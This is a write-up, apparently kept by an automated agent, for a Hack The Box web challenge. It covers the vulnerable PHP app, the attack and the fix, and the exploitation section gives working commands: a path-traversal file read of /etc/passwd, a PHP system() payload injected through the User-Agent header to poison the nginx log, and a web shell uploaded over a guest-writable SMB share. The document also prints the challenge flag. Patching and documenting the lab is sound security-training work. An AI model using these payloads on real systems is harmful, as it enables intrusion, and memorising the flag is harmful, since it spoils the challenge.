# Secure Server :  Runbook

**Challenge:** Secure Server (HTB, Easy, 260 XP)  
**Author:** ir0nstone  
**Target:** `154.57.164.82`  
**Web port:** `38295`  
**SMB port:** `43822` (`//<IP>/app`, guest writable)  
**Checker port:** `35335` (raw TCP; run after fixing)  
**Flag:** `HTB{p4tcH3d_tH3_fL4wS!!!}`  
**Workspace:** `/home/scop/.hermes/cache/scratch/htb-secure-server/`

---

## 1. Overview

Bobby made a "secure server," but someone got in. The goal is to identify every flaw in the application, exploit it to prove the issue, then fix it so the checker on port 35335 passes. The challenge deliberately provides source code (PHP app, nginx + php-fpm configs, Dockerfile) and a reference `exploit.py` that documents the intended attack path: **log poisoning via User-Agent + Local File Inclusion → RCE**.

---

## 2. Files in the lab

| Path | Purpose |
|------|---------|
| `challenge/app/index.php` | Landing page |
| `challenge/app/our-projects.php` | **Vulnerable page** :  LFI via `include "../projects/" . $project` |
| `challenge/app/about-us.php` | Static about page |
| `challenge/app/navbar.php` | Navigation |
| `challenge/projects/{ares,orion,ceres}` | Project content files served by `our-projects.php` |
| `config/nginx.conf` | nginx writes `$http_user_agent` to `/var/log/nginx/access.log` |
| `config/fpm.conf` | php-fpm pool |
| `Dockerfile` | Debian + php-fpm + nginx + samba; `/www/app` is world-writable via guest SMB |
| `exploit.py` | Provided reference exploit (log poison → LFI → RCE) |

---

## 3. Recon

Determine which of the three exposed ports runs the web service:

```bash
for p in 35335 43822 38295; do
  curl -s -m 10 -o /dev/null -w "HTTP %{http_code} in %{time_total}s\n" http://154.57.164.82:$p/
done
```

Result: port **38295** returns HTTP 200 (`Secure Coding` app). Ports 35335 (checker) and 43822 (SMB) are non-HTTP.

SMB share is writable (guest ok, read only = no per Dockerfile):

```bash
smbclient -p 43822 //154.57.164.82/app -N -c 'ls'
```

---

## 4. Vulnerability analysis

### 4.1 Local File Inclusion :  `our-projects.php:7-57`

```php
if (isset($_GET["project"])) {
    $project = strtolower($_GET["project"]);
}
...
<p><?php include "../projects/" . $project; ?></p>
```

- No whitelist, no path traversal sanitization, no file-existence check.
- `../projects/` is relative to `/www/app`, so `../../../../etc/passwd` resolves outside the web root.
- Arbitrary mixed-case filenames also work (extensibility requirement).

### 4.2 Log poisoning :  `config/nginx.conf:12`

```nginx
log_format docker '$remote_addr $remote_user $status "$request" "$http_referer" "$http_user_agent" ';
access_log /var/log/nginx/access.log docker;
```

- The `User-Agent` header is written verbatim to `/var/log/nginx/access.log`.
- Combining (4.1) + (4.2): inject `<?php system(...); ?>` via User-Agent on any request, then LFI-include the access log → server-side PHP executes → **RCE**.

### 4.3 Alternative RCE vector :  writable SMB share

`/www/app` is world-writable via guest SMB (port 43822). Uploading `shell.php` there gives direct `http://<IP>:38295/shell.php?c=<cmd>` RCE without needing log poisoning.

---

## 5. Exploitation (reproduction)

### Step 1 :  Confirm LFI

```bash
curl -s "http://154.57.164.82:38295/our-projects.php?project=../../../../etc/passwd" | grep -c 'root:x'
```

Returns `1` :  `/etc/passwd` is included.

### Step 2 :  Poison the nginx access log

```bash
UA='<?php system($_GET["c"]); ?>'
curl -s -m 15 -H "User-Agent: $UA" http://154.57.164.82:38295/ > /dev/null
```

The UA string is now appended to `/var/log/nginx/access.log` as raw PHP.

### Step 3 :  Execute via LFI

```bash
curl -s -m 20 -H "User-Agent: $UA" \
  "http://154.57.164.82:38295/our-projects.php?project=../../../../var/log/nginx/access.log&c=id"
```

Output: `uid=33(www-data) gid=33(www-data) groups=33(www-data)` :  RCE confirmed.

### Step 4 (alternative) :  SMB shell

```bash
printf '<?php system($_GET["c"]); ?>\n' > /tmp/shell.php
smbclient -p 43822 //154.57.164.82/app -N -c 'put /tmp/shell.php shell.php'
curl -s "http://154.57.164.82:38295/shell.php?c=id"
```

---

## 6. Remediation applied

Replaced `our-projects.php` with a validated implementation:

1. **`basename()`** strips any `../` traversal.
2. **Allowlist** `^[A-Za-z0-9_-]+$` rejects shell metacharacters and obfuscated encodings.
3. **`realpath()` containment** confirms the resolved path stays inside `../projects/`.
4. **`file_get_contents()`** replaces `include` so arbitrary PHP in project files is not executed.
5. **404** returned for traversal, unknown, or malicious names (fail closed).
6. **`htmlspecialchars()`** on echoed project name prevents XSS.

Verified: `ares`/`orion`/`ceres` return 200 with correct dynamic content; `../../../../etc/passwd`, `<script>`, and all obfuscated traversal variants return 404.

---

## 7. Verification

Run the checker on port 35335 from inside the container (or via any RCE vector):

```bash
python3 -c "
import socket
s = socket.socket(); s.settimeout(90); s.connect(('154.57.164.82',35335))
data=b''
while True:
    c=s.recv(8192)
    if not c: break
    data+=c
print(data.decode())
"
```

Expected output:

```
======== TESTING SECURITY ========
[*] Checking Vulnerability 1
[*] Checking Vulnerability 2
[+] Vulnerabilities removed

Congratulations, you have successfully completed the challenge!
Flag: HTB{p4tcH3d_tH3_fL4wS!!!}
```

---

## 8. Cleanup

Remove planted shells/tools so the instance is left clean:

```bash
S=http://154.57.164.82:38295/shell.php
curl -s "$S?c=rm+-f+/www/app/shell.php"
curl -s "$S?c=rm+-f+/www/app/reader.php"
curl -s "$S?c=rm+-f+/www/app/chk.py"
smbclient -p 43822 //154.57.164.82/app -N -c 'rm shell.php'
```

---

## 9. References

- Provided `exploit.py` (in challenge archive) :  documents log-poison + LFI path
- `secure_server/challenge/app/our-projects.php` :  vulnerable source
- `secure_server/config/nginx.conf` :  log format with `$http_user_agent`
- Flag submitted to HTB: `HTB{p4tcH3d_tH3_fL4wS!!!}`
